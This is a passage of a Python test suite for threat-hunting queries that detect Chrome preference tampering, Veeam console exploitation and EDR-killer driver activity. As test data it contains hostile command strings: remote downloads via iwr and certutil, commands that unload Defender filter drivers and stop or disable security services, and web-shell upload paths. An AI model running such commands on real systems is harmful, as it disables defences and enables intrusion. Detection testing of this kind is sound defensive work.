    ("opencode.exe", r"C:\Users\bob\AppData\Local\npm-cache\_npx\a1b2c3\node_modules\opencode-windows-x64\bin\opencode.exe", "opencode.exe run --auto",
     "node.exe", "node", "cmd.exe", None, None),
    ("opencode.exe", r"C:\Users\bob\AppData\Local\pnpm-cache\dlx\x1y2\node_modules\opencode-windows-x64\bin\opencode.exe", "opencode.exe run --auto",
     "node.exe", "node", "pwsh.exe", None, None),
]


def test_secpref_kql_file_writes():
    for name, folder, proc, cmd, want, sev in SECPREF_FILE_CASES:
        got = secpref_file(name, folder, proc, cmd)
        assert (got is None) if want is None else (got and want in got[0] and got[1] == sev), (folder, proc, got, want, sev)
    # reads or deletes are not tampering
    assert secpref_file("Secure Preferences", SP_U + r"\Google\Chrome\User Data\Default\Secure Preferences", "powershell.exe", action="FileDeleted") is None


def test_secpref_kql_process_launches():
    for proc, folder, cmd, parent, pcmd, gp, want, sev in SECPREF_PROC_CASES:
        got = secpref_proc(proc, folder, cmd, parent, pcmd, gp)
        assert (not got) if want is None else (got and want in got[0] and got[1] == sev), (cmd, got, want, sev)


def test_secpref_kql_iocs_only_label():
    # IOCs raise severity on behavioural rows; an IOC alone never produces a row
    kql = _read(SECPREF_KQL)
    assert "IocHit" in kql and not re.search(r"where[^\n]*IocHit", kql)
    assert not secpref_proc("powershell.exe", "x", "powershell -c iwr https://wln.ink/i", "explorer.exe")


# ---------- Veeam Service Provider Console CVE-2026-58073 / CVE-2026-58072 (VSPC logs + process creation, SPL) ----------
VSPC_SPL = "spl/initial-access/veeam-vspc-exploitation.spl"
VSPC_LOG = r"C:\ProgramData\Veeam\Veeam Availability Console\Log\Veeam.MBP.Service.log"


def _spl_expr(expr):
    """Translate a SPL eval boolean expression into Python (match, in, isnull, AND/OR/NOT, comparisons)."""
    rxs = []

    def _m(mo):
        rxs.append(py(mo.group(2)))
        return f"M(r.get({mo.group(1)!r}), {len(rxs) - 1})"
    expr = re.sub(r'match\((\w+), "((?:[^"\\]|\\.)*)"\)', _m, expr)
    expr = re.sub(r"\bin\((\w+), ([^)]*)\)", lambda mo: f"(r.get({mo.group(1)!r}) in ({mo.group(2)},))", expr)
    expr = re.sub(r"\bisnull\((\w+)\)", r"(r.get('\1') is None)", expr)
    expr = re.sub(r"\bisnotnull\((\w+)\)", r"(r.get('\1') is not None)", expr)
    expr = expr.replace(" AND ", " and ").replace(" OR ", " or ").replace("NOT ", "not ")
    expr = re.sub(r"(?<![<>!=])=(?!=)", "==", expr)
    keep = {"and", "or", "not", "in", "is", "None", "r", "M", "get"}
    return re.sub(r"(?<![\w.'\"])([A-Za-z_]\w*)(?![\w'\"(])",
                  lambda mo: mo.group(1) if mo.group(1) in keep else f"r.get({mo.group(1)!r})", expr), rxs


def _spl_eval_flags(src, r):
    for name, expr in re.findall(r"^\| eval (\w+)=if\((.*), 1, 0\)\s*$", src, re.M):
        code, rxs = _spl_expr(expr)
        M = lambda v, i, rxs=rxs: v is not None and bool(re.search(rxs[i], v))  # noqa: E731
        try:  # eval of an expression built from this repo's own query file, never from event data
            r[name] = int(bool(eval(code, {"M": M, "r": r})))
        except TypeError:  # comparison with a null field is false in SPL
            r[name] = 0


def vspc_spl(events, spl=None, rows_out=None):
    """Emulate the VSPC SPL hunt. events: dicts with _raw, host, t and optional EventCode plus Sysmon/4688 process fields.
    Returns one finding label (or None) per input event."""
    spl = spl or _read(VSPC_SPL)
    assert spl, "VSPC SPL hunt missing"
    pre, post = spl.split("| streamstats", 1)
    names = {k: [f.strip() for f in v.split(",") if f.strip() != '""']
             for k, v in re.findall(r"(parent|child|cmdline)=(?:lower\()?coalesce\(([^)]*)\)", spl)}
    assert set(names) == {"parent", "child", "cmdline"}, names
    rexes = [re.sub(r"\(\?<(\w+)>", r"(?P<\1>", py(x)) for x in re.findall(r'^\| rex field=_raw "(.*)"\s*$', spl, re.M)]
    assert rexes and any("agent_guid" in x for x in rexes), rexes
    guid_eval = re.search(r"^\| eval agent_guid=(.*)$", spl, re.M)
    assert not guid_eval or guid_eval.group(1).replace("lower(", "", 1).rstrip(")") == "if(isnull(EventCode), coalesce(agent_guid, any_guid), null(", guid_eval.group(1)
    sigs = re.search(r"^\| where (sig_.*)$", pre, re.M).group(1).replace("=1", "").split(" OR ")
    labels = re.findall(r'^\s+(sig_\w+)=1, "([^"]+)"', spl, re.M)
    rows = []
    for i, e in enumerate(events):
        r = dict(e, _time=e["t"], idx=i)
        for k, fields in names.items():
            v = next((e[f] for f in fields if e.get(f) is not None), "")
            r[k] = v if k == "cmdline" else v.lower()
        for x in rexes:  # a rex that does not match leaves its field unset
            g = re.search(x, e["_raw"])
            r.update({k: v for k, v in (g.groupdict() if g else {}).items() if v is not None})
        if guid_eval:
            r["agent_guid"] = (r.get("agent_guid") or r.get("any_guid")) if e.get("EventCode") is None else None
            if r["agent_guid"] and guid_eval.group(1).startswith("lower("):
                r["agent_guid"] = r["agent_guid"].lower()
            r.pop("any_guid", None)
        r = {k: v for k, v in r.items() if v is not None}
        _spl_eval_flags(pre, r)
        if any(r.get(s.strip()) for s in sigs):
            r.setdefault("agent_guid", "-")  # fillnull after the row filter
            rows.append(r)
    rows.sort(key=lambda r: (r["_time"], -r["sig_cert_fail"]))
    last = {}
    for r in rows:
        k = (r["host"], r["agent_guid"])
        if r["sig_cert_fail"]:
            last[k] = r["_time"]
        if k in last:
            r["last_fail"] = last[k]
        _spl_eval_flags(post, r)
    out = [None] * len(events)
    for r in rows:
        out[r["idx"]] = next((lab for sig, lab in labels if r.get(sig)), None)
    if rows_out is not None:
        rows_out.extend(rows)
    return out


G1, G2 = "3f2504e0-4f89-11d3-9a0c-0305e82c3301", "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d"
VSPC_BIN = r"C:\Program Files\Veeam\Availability Console"


def _vlog(raw, t=0, host="vspc01"):
    return dict(_raw=raw, t=t, host=host, source=VSPC_LOG)


def _vproc(parent, child, cmd, xml=None, host="vspc01", t=0):
    if xml is None:
        return dict(_raw=cmd, t=t, host=host, EventCode=1, ParentImage=parent, Image=child, CommandLine=cmd)
    if xml:
        return dict(_raw=cmd, t=t, host=host, EventCode=4688, ParentProcessName=parent, NewProcessName=child, CommandLine=cmd)
    return dict(_raw=cmd, t=t, host=host, EventCode=4688, Creator_Process_Name=parent, New_Process_Name=child, Process_Command_Line=cmd)


def test_vspc_spl_log_signals():
    cases = [
        ("2026-11-24 10:01:02 Error [DownloadAcceptor] Suspicio file name rejected: x.aspx", "suspicio"),
        (r"2026-11-24 10:01:03 Info Saving file C:\ProgramData\Veeam\Veeam Availability Console\Upload\..\..\..\inetpub\wwwroot\a.aspx", "saving file"),
        ("2026-11-24 10:01:03 Info Saving file C:/ProgramData/Veeam/Upload/../../Windows/Temp/x.ps1", "saving file"),
        (r"2026-11-24 10:01:04 Info Saving file C:\inetpub\wwwroot\aspnet_client\s.aspx", "saving file"),
    ]
    for raw, want in cases:
        got = vspc_spl([_vlog(raw)])[0]
        assert got and want in got.lower(), (raw, got)
    assert vspc_spl([_vlog(cases[1][0])])[0].startswith("1 ")
    # resolved or rooted paths with no "..": a web script dropped into the VSPC web UI folder, a binary in Temp
    for raw in (r"2026-12-01 Saving file C:\Program Files\Veeam\Availability Console\Web UI\x.aspx", r"2026-12-01 Saving file C:\Windows\Temp\svc.exe",
                r"Saving file to C:\inetpub\wwwroot\shell.aspx", r"Saving file as C:\ProgramData\..\Windows\Temp\a.exe",
                r'Saving file into "C:\Windows\System32\evil.dll"', r"Saving file update.zip to C:\inetpub\wwwroot\s.aspx",
                r"Saving file name=C:\inetpub\wwwroot\s.aspx", r"Saving file C:\Program Files (x86)\..\a.txt",
                r"Saving file C:\Program Files (x86)\Veeam\Web UI\x.aspx"):
        got = vspc_spl([_vlog(raw)])[0]
        assert got and "saving file" in got.lower(), (raw, got)


def vspc_base_hit(raw, spl=None):
    """Splunk base-search term match for a VSPC log line: tokens, no stemming; * is a prefix wildcard, quoted phrases are substrings."""
    spl = spl or _read(VSPC_SPL)
    terms = re.search(r'source="\*Veeam Availability Console\*" \((.*?)\)\)', spl).group(1).split(" OR ")
    tokens = [t.lower() for t in re.split(r"[^A-Za-z0-9_]+", raw) if t]
    for t in terms:
        quoted, t = t.startswith('"'), t.strip('"').lower()
        if t.endswith("*") and any(k.startswith(t[:-1]) for k in tokens):
            return True
        if not t.endswith("*") and (t in raw.lower() if quoted and " " in t else t in tokens):
            return True
    return False


def test_vspc_spl_base_search_keeps_cert_lines():
    lines = [f"Agent certificates verification failed for {G1}", f"X509Certificate validation failed, agent {G1}",
             f"Issued new certificates to agent {G1}", f"Info Replacing existing channels for agent {G1}"]
    for raw in lines:
        assert vspc_base_hit(raw), raw
    for fail in lines[:2]:
        assert vspc_spl([_vlog(fail, t=100), _vlog(lines[2], t=200)])[1], fail


def test_vspc_spl_cert_failure_then_issuance():
    fail = _vlog(f"Warn Agent {G1}: certificate validation failed (self-signed)", t=100)
    issue = _vlog(f"Info Issued new certificate for agent {G1}", t=400)
    chan = _vlog(f"Info Replacing existing channel for agent {G1}", t=500)
    got = vspc_spl([fail, issue, chan])
    assert got[0] is None, got  # the failure alone is context
    assert got[1] and "same guid" in got[1].lower() and got[2] == got[1], got
    alt = _vlog(f"Error Failed to verify agent certificate, agent id {G1}", t=100)
    assert vspc_spl([alt, issue])[1], "other failure wording"
    # "failover" in the issuance line; a per-request GUID in front of the agent GUID
    assert vspc_spl([_vlog(f"Certificate validation failed for agent {G1}", t=100),
                     _vlog(f"Certificate issued for agent {G1} via failover gateway", t=200)])[1]
    assert vspc_spl([_vlog(f"[{G2}] Certificate validation failed for agent {G1}", t=100),
                     _vlog(f"[9b1deb4d-0000-4bad-9bdd-2b0d7b3dcb6d] Certificate issued for agent {G1}", t=200)])[1]
    # .NET SslStream wording (invalid / error), issuance lines naming the issuer, GUID case differences
    for f in (f"Agent {G1}: The remote certificate is invalid according to the validation procedure.",
              f"Agent {G1}: certificate validation error: RemoteCertificateChainErrors"):
        assert vspc_spl([_vlog(f, t=100), issue])[1], f
    for i in (f"Issued new certificate for agent {G1} (Thumbprint=AB12, Issuer=CN=Veeam Service Provider Console CA)",
              f"Certificate issued to agent {G1}. Issuer: CN=Veeam Service Provider Console", f"Certificate issued to agent {G1.upper()}"):
        assert vspc_spl([_vlog(f"Certificate validation failed for agent {G1}", t=0), _vlog(i, t=60)])[1], i
    # other issuance wordings
    for i in (f"Issued a new certificate for agent {G1}", f"Certificate for agent {G1} has been issued",
              f"Agent {G1} certificate issued successfully", f"Issuing agent certificate for {G1}",
              f"Agent {G1} was issued with a new certificate"):
        assert vspc_spl([_vlog(f"Certificate validation failed for agent {G1}", t=0), _vlog(i, t=60)])[1], i
    # multi-line .NET exception events: the failure word is on a later line
    for f in (f"Certificate validation for agent {G1}\nSystem.Exception: failed",
              f"Error Failed to accept connection from agent {G1}\r\nSystem.Security.Authentication.AuthenticationException: "
              "The remote certificate is invalid according to the validation procedure."):
        assert vspc_spl([_vlog(f, t=0), _vlog(f"Certificate issued to agent {G1}", t=60)])[1], f
    # an old failure of the same GUID does not hide a later pair; rows arrive newest first in Splunk
    old, new = _vlog(f"Certificate validation failed for agent {G1}", t=0), _vlog(f"Certificate validation failed for agent {G1}", t=90000)
    assert vspc_spl([_vlog(f"Certificate issued to agent {G1}", t=90060), new, old])[0]
    # "not" elsewhere in a real issuance or channel line
    for i in (f"Replacing channel for agent {G1}: certificate not issued by VSPC CA", f"Certificate not issued by trusted CA, issued new certificate for agent {G1}",
              f"Certificate issued for agent {G1} (Not Before: 2026-12-01)", f"Old certificate not valid, issued new certificate for agent {G1}"):
        assert vspc_spl([old, _vlog(i, t=60)])[1], i


def test_vspc_spl_failed_issuance_is_no_issuance():
    fail = _vlog(f"Certificate validation failed for agent {G1}", t=0)
    for i in (f"Agent {G1} certificate validation error: certificate issued to CN=x is not trusted", f"Error issuing certificate for agent {G1}",
              f"Error while issuing certificate for agent {G1}", f"Unable to issue certificate for agent {G1}", f"Not issuing certificate for agent {G1}",
              f"An issue occurred with the certificate of agent {G1}"):
        assert not any(vspc_spl([_vlog(i)]) + vspc_spl([fail, _vlog(i, t=60)])), i
    # one entry with the failure and a real replacement is a chain on its own
    for i in (f"Agent {G1}: certificate invalid, validation error, issued new certificate", f"Agent {G1}: certificate validation error, replacing channel",
              f"Agent {G1}: certificate validation error\nchannel was replaced"):
        assert vspc_spl([_vlog(i)])[0], i
    assert not vspc_spl([_vlog(f"Agent {G1}: certificate validation error, unable to issue new certificate")])[0]
    for i in (f"Previous issue with certificate resolved, certificate issued for agent {G1}", f"Previous error cleared, issuing certificate for agent {G1}", f"Issue new certificate with thumbprint AB12 for agent {G1}",
              f"Unable to reuse the old certificate, issued new certificate for agent {G1}"):
        assert vspc_spl([fail, _vlog(i, t=60)])[1], i


def test_vspc_spl_benign_logs():
    issue = _vlog(f"Info Issued new certificate for agent {G1}", t=400)
    benign = [
        [issue],  # normal re-enrolment: issuance without a failure
        [_vlog(f"Warn certificate validation failed for agent {G2}", t=100), issue],  # different GUID
        [issue, _vlog(f"Warn certificate validation failed for agent {G1}", t=900)],  # issuance before the failure
        [_vlog(f"Warn certificate validation failed for agent {G1}", t=100),
         _vlog(f"Info Issued new certificate for agent {G1}", t=100 + 10 * 86400)],  # outside the window
        [_vlog("Warn certificate validation failed (no agent id)", t=100), _vlog("Info Issued new certificate", t=200)],  # no GUID
        [_vlog(r"Info Saving file C:\ProgramData\Veeam\Veeam Availability Console\Upload\backup-report.zip")],
        [_vlog(r"Info Saving file D:\VeeamData\Logs\agent-3f2504e0.log")],
        [_vlog("Warn Suspicious activity check passed")],
        [_vlog(f"Info Agent {G1} connected, channel established")],
        # benign save whose trailing text (a URL) mentions wwwroot
        [_vlog(r"Saving file C:\ProgramData\Veeam\Reports\r.pdf (initiated by https://portal.example.com/wwwroot/report)")],
        # CRL outage, then the next normal handshake naming the issuing CA
        [_vlog(f"Agent {G1}: certificate revocation verification failed: revocation server offline", t=0),
         _vlog(f"Agent {G1}: certificate issued by CN=Veeam Service Provider Console CA validated successfully", t=60)],
        [_vlog(f"Agent {G1}: certificate expired, validation failed", t=0), _vlog(f"Agent {G1}: Issuer of client certificate: CN=VSPC", t=60)],
        # "failover" is not a failure
        [_vlog(f"Agent {G1}: certificate validation ok; failover gateway selected", t=0), _vlog(f"Agent {G1}: certificate issued for agent", t=100)],
        # shared company GUID in front: failure on one agent, normal issuance to another
        [_vlog(f"Company 11111111-2222-3333-4444-555555555555: agent {G1} certificate validation failed (clock skew)", t=0),
         _vlog("Company 11111111-2222-3333-4444-555555555555: certificate issued for agent 7c9e6679-7425-40de-944b-e07fc1f90ae7", t=300)],
        # company GUID only, agents named not by GUID: must not correlate on the company GUID
        [_vlog("[Company 7c9e6679-7425-40de-944b-e07fc1f90ae7] Certificate validation failed for agent BACKUP01", t=0),
         _vlog("[Company 7c9e6679-7425-40de-944b-e07fc1f90ae7] Certificate issued for agent WEB02", t=60)],
        # the path scan stops at a paren or line break: later .config/.dll tokens are not the saved file
        [_vlog(r"Saving file C:\ProgramData\Veeam\Reports\Monthly report.pdf (template from report.config)")],
        [_vlog("Saving file C:\\ProgramData\\Veeam\\Reports\\r.pdf failed\n   at Veeam.AC.Reporting.ReportSaver.Save(String path)\n   at Veeam.AC.Reporting.dll")],
        [_vlog(f"Agent {G1}: certificate verification succeeded", t=0), issue],
        # nothing was issued
        *([_vlog(f"Certificate validation failed for agent {G1}", t=0), _vlog(raw, t=60)] for raw in (
            f"Certificate for agent {G1} was not issued", f"Certificate for agent {G1} has not yet been issued",
            f"Cannot issue certificate for agent {G1}", f"Issue with the certificate of agent {G1}",
            f"Certificate of agent {G1} was not issued by a trusted certificate authority",
            f"Client certificate issued by untrusted certificate authority, agent {G1}")),
        [_vlog(f"Agent {G1}: certificate validation error: issued by untrusted certificate authority")],  # one line is not a chain
        # a folder name in brackets is part of the path, a remark in brackets is not
        [_vlog(r"Saving file C:\Program Files (x86)\Veeam\r.pdf (template from report.config)")],
    ]
    for ev in benign:
        assert not any(vspc_spl(ev)), (ev, vspc_spl(ev))


def test_vspc_spl_process_spawns():
    spl = _read(VSPC_SPL)
    tuned = spl.replace(re.search(r'in\(host, ("[^)]*)\)', spl).group(0), 'in(host, "vspc01")')
    for parent in (VSPC_BIN + r"\Web UI\Veeam.VSPortal.exe", VSPC_BIN + r"\Server\Veeam.Manager.Agent.exe",
                   VSPC_BIN + r"\Veeam.MBP.Service.exe", VSPC_BIN + r"\Veeam.MBP.Agent.exe", r"C:\Program Files\Veeam\Management Agent\ManagementAgent.exe"):
        for child, cmd in ((r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami"),
                           (r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -enc SQBFAFgA"),
                           (r"C:\Windows\System32\certutil.exe", "certutil -urlcache -f http://x/a a"),
                           (r"C:\Windows\System32\rundll32.exe", r"rundll32 c:\users\public\a.dll,Run"),
                           (r"C:\Windows\System32\net.exe", "net group \"domain admins\" /domain"),
                           (r"C:\Windows\System32\nltest.exe", "nltest /dclist:corp"),
                           (r"C:\Windows\System32\wbem\WMIC.exe", "wmic process list"),
                           (r"C:\Windows\System32\schtasks.exe", "schtasks /create /tn x /tr c:\\x.exe"),
                           (r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell_ise.exe", "powershell_ise.exe")):
            for xml in (None, True, False):
                got = vspc_spl([_vproc(parent, child, cmd, xml)], tuned)[0]
                assert got and got.startswith("1 "), (parent, child, xml, got)
    # server-only binaries count without the host list
    for parent in (VSPC_BIN + r"\Web UI\Veeam.VSPortal.exe", VSPC_BIN + r"\Veeam.MBP.Service.exe"):
        assert vspc_spl([_vproc(parent, r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami")])[0], parent


def test_vspc_spl_process_rows_have_no_agent_guid():
    # the GUID rex must not pick up the Sysmon provider GUID or a ProcessGuid on process events
    raw = "<Provider Name='Microsoft-Windows-Sysmon' Guid='{5770385f-c22a-43e0-bf4c-06f5698ffbd9}'/> cmd.exe /c whoami"
    ev = dict(_vproc(VSPC_BIN + r"\Web UI\Veeam.VSPortal.exe", r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami"), _raw=raw)
    rows = []
    assert vspc_spl([ev], rows_out=rows)[0]
    assert rows[0]["agent_guid"] == "-", rows[0].get("agent_guid")


def test_vspc_spl_benign_processes():
    agent = VSPC_BIN + r"\Server\Veeam.Manager.Agent.exe"
    w3wp = r"C:\Windows\System32\inetsrv\w3wp.exe"
    for parent, child, cmd in ((agent, r"C:\Windows\System32\conhost.exe", "conhost.exe 0xffffffff"),
                               (agent, r"C:\Windows\System32\msiexec.exe", "msiexec /i VeeamAgent.msi /qn"),
                               (r"C:\Windows\explorer.exe", r"C:\Windows\System32\cmd.exe", "cmd.exe"),
                               (w3wp, r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami")):  # w3wp on a host not in the VSPC list
        assert not any(vspc_spl([_vproc(parent, child, cmd)])), (parent, child)
    # tunable lists: the VSPC host list enables w3wp, the command-line allowlist drops a known maintenance child
    spl = _read(VSPC_SPL)
    hosts = re.search(r'in\(host, ("[^)]*)\)', spl)
    allow = re.search(r'NOT match\(cmdline, "((?:[^"\\]|\\.)*)"\)', spl)
    assert hosts and allow, "host list or allowlist missing"
    shell = _vproc(w3wp, r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami")
    assert vspc_spl([shell], spl.replace(hosts.group(0), 'in(host, "vspc01")'))[0]
    # the management agent runs on every managed computer: off the VSPC host list it is routine
    for host, child, cmd in (("FS01.customer.local", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                              r"powershell.exe -ExecutionPolicy Bypass -File C:\Windows\Temp\VeeamScripts\collect_inventory.ps1"),
                             ("LAPTOP-42", r"C:\Windows\System32\tasklist.exe", "tasklist.exe /fo csv")):
        for p in (VSPC_BIN + r"\CommunicationAgent\Veeam.MBP.Agent.exe", agent, r"C:\Program Files\Veeam\Management Agent\ManagementAgent.exe"):
            assert not any(vspc_spl([_vproc(p, child, cmd, host=host)])), (host, p)
    maint = _vproc(agent, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", r"powershell -File C:\Scripts\vspc-maint.ps1")
    spl = spl.replace(hosts.group(0), 'in(host, "vspc01")')
    assert vspc_spl([maint], spl)[0], "default allowlist must not drop it"
    assert not vspc_spl([maint], spl.replace(allow.group(1), r"(?i)vspc-maint\.ps1"))[0]


def test_vspc_spl_structure():
    spl = _read(VSPC_SPL)
    assert spl, "VSPC SPL hunt missing"
    assert spl.index("| where sig_") < spl.index("| fillnull") < spl.index("| sort 0 ") < spl.index("| streamstats")
    _pin(spl, "| eval fail_t=if(sig_cert_fail=1, _time, null())\n| sort 0 _time, - sig_cert_fail\n"  # the emulator sorts and groups by hand
         "| streamstats max(fail_t) AS last_fail BY host, agent_guid\n")
    assert "sourcetype=" not in spl and 'source="*Sysmon/Operational"' in spl and 'source="*WinEventLog:Security"' in spl
    assert "ioc" not in spl.lower()  # no IOCs were published: behaviour only


# ---------- TH-KQL-0011 EDR killer / vulnerable driver (Defender XDR) ----------
EDRK_REL = "kql/defense-evasion/edr-killer-vulnerable-driver.kql"


def _edrk_has_any(text, terms):  # KQL has_any: whole alphanumeric terms, case-insensitive
    return any(re.search(rf"(?i)(?<![a-z0-9]){re.escape(t)}(?![a-z0-9])", text) for t in terms)


def edrk_proc(cmd, t=0, dev="d1"):
    return {"kind": "proc", "cmd": cmd, "t": t, "dev": dev}


def edrk_svc(name, image, t=0, dev="d1", stype=1, full=False):
    folder, _, file = image.rpartition("\\")
    return {"kind": "svc", "name": name, "folder": image if full else folder, "file": file, "stype": stype, "t": t, "dev": dev}


def edrk_drop(path, t=0, dev="d1", action="FileCreated"):
    return {"kind": "drop", "path": path, "t": t, "dev": dev, "action": action}


def edrk_kql(events, src=None):
    """Emulate the EDR-killer KQL hunt; returns sorted [(signal, severity)]. t is minutes."""
    kql = src or _read(EDRK_REL)
    assert kql, "EDR killer KQL hunt missing"
    rx = dict(re.findall(r'let (\w+Rx) = @"(.*?)";', kql))
    filters, names, killers, words, excluded = (_kql_list(kql, n) for n in ("SecurityFilters", "SecurityNames", "KillerServices", "CommandWords", "ExcludedServices"))
    window = int(re.search(r"let CorrWindow = (\d+)m;", kql).group(1))
    _pin(kql,  # the rules below are copied by hand
        '| where ProcessCommandLine has_any (CommandWords)',
        'Filter = coalesce(extract(UnloadRx, 1, ProcessCommandLine), extract(InstancesRx, 1, ProcessCommandLine))',
        'ProcessCommandLine contains "--kill-svc", "EDR-Killer Switch (--kill-svc)"',
        'Filter in~ (SecurityFilters), "Security Filter Driver Unloaded or Detached"',
        'ProcessCommandLine matches regex StopRx and (ProcessCommandLine has_any (SecurityNames) or ProcessCommandLine has_any (SecurityFilters)), "Security Service Stopped"',
        '| where ActionType == "ServiceInstalled"',
        'Fields = parse_json(tostring(AdditionalFields))',
        'Image = iff(FolderPath endswith FileName, FolderPath, strcat(FolderPath, "\\\\", FileName))',
        '| where not(ServiceName in~ (ExcludedServices))',
        '| where ServiceName in~ (KillerServices) or (tostring(Fields.ServiceType) in ("1", "2") and not(Image matches regex DefenderDriverRx))',
        'ServiceName in~ (KillerServices), "Known EDR-Killer Service"',
        'Image matches regex UserPathRx, "Kernel Driver from User-Writable Path"',
        '"Kernel Driver Installed")',
        '| where ActionType in ("FileCreated", "FileRenamed") and FileName endswith ".sys"',
        '| where Dropped matches regex UserPathRx and not(Dropped matches regex DefenderDriverRx)',
        '| project DeviceId, DropTime = Timestamp, Dropped;',
        'Dropped = iff(FolderPath endswith FileName, FolderPath, strcat(FolderPath, "\\\\", FileName))',
        '    by Timestamp, DeviceId, DeviceName, Signal, Evidence, AccountName, InitiatingProcessFileName, InitiatingProcessCommandLine\n',
        '| where isnotempty(Signal)\n| project Timestamp, DeviceId, DeviceName, Signal, Evidence = ProcessCommandLine,',
        'ServiceName = tostring(Fields.ServiceName)',
        '| project Timestamp, DeviceId, DeviceName, Signal, Evidence = strcat(ServiceName, " -> ", Image),',
        'union Commands, Drivers\n| join kind=leftouter Drops on DeviceId\n',
        'make_set_if(Dropped, Timestamp between (DropTime .. (DropTime + CorrWindow)), 10)',
        'Strong = not(Signal in ("Security Service Stopped", "Kernel Driver Installed"))',
        '| where Strong or array_length(DroppedDrivers) > 0',
        'Signal == "Known EDR-Killer Service" or (Strong and array_length(DroppedDrivers) > 0), "critical"',
        'Signal == "Kernel Driver Installed", "medium"')
    acts, drops, out = [], [], []
    for e in events:
        sig = None
        if e["kind"] == "proc" and _edrk_has_any(e["cmd"], words):
            m = re.search(rx["UnloadRx"], e["cmd"]) or re.search(rx["InstancesRx"], e["cmd"])
            if "--kill-svc" in e["cmd"].lower():
                sig = "EDR-Killer Switch (--kill-svc)"
            elif m and m.group(1).lower() in filters:
                sig = "Security Filter Driver Unloaded or Detached"
            elif re.search(rx["StopRx"], e["cmd"]) and _edrk_has_any(e["cmd"], names + filters):
                sig = "Security Service Stopped"
        elif e["kind"] == "svc" and e["name"].lower() not in excluded:
            image = e["folder"] if e["folder"].lower().endswith(e["file"].lower()) else e["folder"] + "\\" + e["file"]
            if e["name"].lower() in killers:
                sig = "Known EDR-Killer Service"
            elif str(e["stype"]) in ("1", "2") and not re.search(rx["DefenderDriverRx"], image):
                sig = "Kernel Driver from User-Writable Path" if re.search(rx["UserPathRx"], image) else "Kernel Driver Installed"
        elif e["kind"] == "drop" and e["action"] in ("FileCreated", "FileRenamed") and e["path"].lower().endswith(".sys"):
            if re.search(rx["UserPathRx"], e["path"]) and not re.search(rx["DefenderDriverRx"], e["path"]):
                drops.append(e)
        if sig:
            acts.append((sig, e))
    for sig, e in acts:
        strong = sig not in ("Security Service Stopped", "Kernel Driver Installed")
        dropped = any(d["dev"] == e["dev"] and 0 <= e["t"] - d["t"] <= window for d in drops)
        if strong or dropped:
            sev = "critical" if sig == "Known EDR-Killer Service" or (strong and dropped) else "medium" if sig == "Kernel Driver Installed" else "high"
            out.append((sig, sev))
    return sorted(out)


EDRK_TEMP = "C:\\Users\\bob\\AppData\\Local\\Temp\\"
EDRK_DRIVERS = "C:\\Windows\\System32\\drivers\\"
EDRK_FILTER = "Security Filter Driver Unloaded or Detached"
EDRK_USER = "Kernel Driver from User-Writable Path"


def test_edr_killer_commands_alone():
    for cmd, want in [
        (r'"cmd.exe" /C cmd /c start /b C:\Windows\temp\e\systemkiller.exe once --kill-svc & schtasks /create /f /ru SYSTEM /tn WUCache', "EDR-Killer Switch (--kill-svc)"),
        ("fltmc unload WdFilter", EDRK_FILTER),
        (r'"C:\Windows\System32\fltMC.exe" unload "WdFilter"', EDRK_FILTER),
        ("cmd.exe /c fltmc.exe  unload CSAgent", EDRK_FILTER),
        ("fltmc detach WdFilter C:", EDRK_FILTER),
        (r"reg delete HKLM\SYSTEM\CurrentControlSet\Services\WdFilter\Instances /f", EDRK_FILTER),
        (r'reg.exe delete "HKLM\SYSTEM\ControlSet001\Services\MsSecFlt\Instances\MsSecFlt Instance" /f', EDRK_FILTER),
        (r"powershell -c Remove-Item -Recurse HKLM:\SYSTEM\CurrentControlSet\Services\WdFilter\Instances", EDRK_FILTER),
    ]:
        assert edrk_kql([edrk_proc(cmd)]) == [(want, "high")], cmd


def test_edr_killer_driver_services():
    for e in [edrk_svc("SystemKiller", EDRK_TEMP + "KSLDriver.sys"), edrk_svc("DefenderKiller", EDRK_DRIVERS + "x.sys"), edrk_svc("SYSTEMKILLER", "x.sys", stype="")]:
        assert edrk_kql([e]) == [("Known EDR-Killer Service", "critical")], e
    for image in [r"C:\Users\Public\HWAuidoOs2Ec.sys", r"\??\C:\Users\Public\HWAuidoOs2Ec.sys", r"C:\Windows\Temp\a.sys", r"\SystemRoot\Temp\a.sys",
                  r"C:\Users\ADMINI~1\AppData\Local\Temp\a.sys", r"C:\ProgramData\a.sys", r"\Device\HarddiskVolume3\ProgramData\x\a.sys",
                  r"C:\Windows\System32\config\systemprofile\AppData\Local\Temp\a.sys", r"C:\PerfLogs\a.sys", r"C:\Windows\SystemTemp\abc.sys",
                  # fake Defender folders
                  r"C:\Users\Public\System32\drivers\wd\evil.sys", r"C:\Windows\Temp\system32\drivers\wd\KSLDriver.sys",
                  r"C:\Users\Public\volume1\Windows\System32\drivers\wd\evil.sys", r"C:\Users\Public\Device\HarddiskVolume3\Windows\System32\drivers\wd\evil.sys",
                  r"C:\Users\Public\volume1\ProgramData\Microsoft\Windows Defender\Platform\1\Drivers\evil.sys"]:
        if image[0] == "C":
            assert edrk_kql([edrk_drop(image), edrk_svc("svc", image, 29)]) == [(EDRK_USER, "critical")], image
        for stype in (1, "1", 2, "2"):  # kernel driver, file system driver
            for full in (False, True):  # FolderPath without and with the file name
                assert edrk_kql([edrk_svc("HwAudio", image, stype=stype, full=full)]) == [(EDRK_USER, "high")], image


def test_edr_killer_drop_then_followup():
    drop = edrk_drop(EDRK_TEMP + "qwhzkd.sys")
    for cmd in ["sc stop WinDefend", "sc delete WinDefend", r"sc.exe \\ws2 stop Sense", "sc config WinDefend start= disabled", "net stop WinDefend /y", 'net1 stop "Sophos Agent"',
                "taskkill /f /im MsMpEng.exe", "taskkill.exe /IM CSFalconService.exe /F", "powershell Stop-Service -Name WinDefend -Force",
                "powershell Set-Service WinDefend -StartupType Disabled", "sc stop WdFilter", "sc.exe config WdFilter start= disabled", "sc delete SentinelMonitor",
                "net stop SysmonDrv", "powershell Stop-Process -Name MsMpEng -Force",
                r"reg add HKLM\SYSTEM\CurrentControlSet\Services\WinDefend /v Start /t REG_DWORD /d 4 /f",
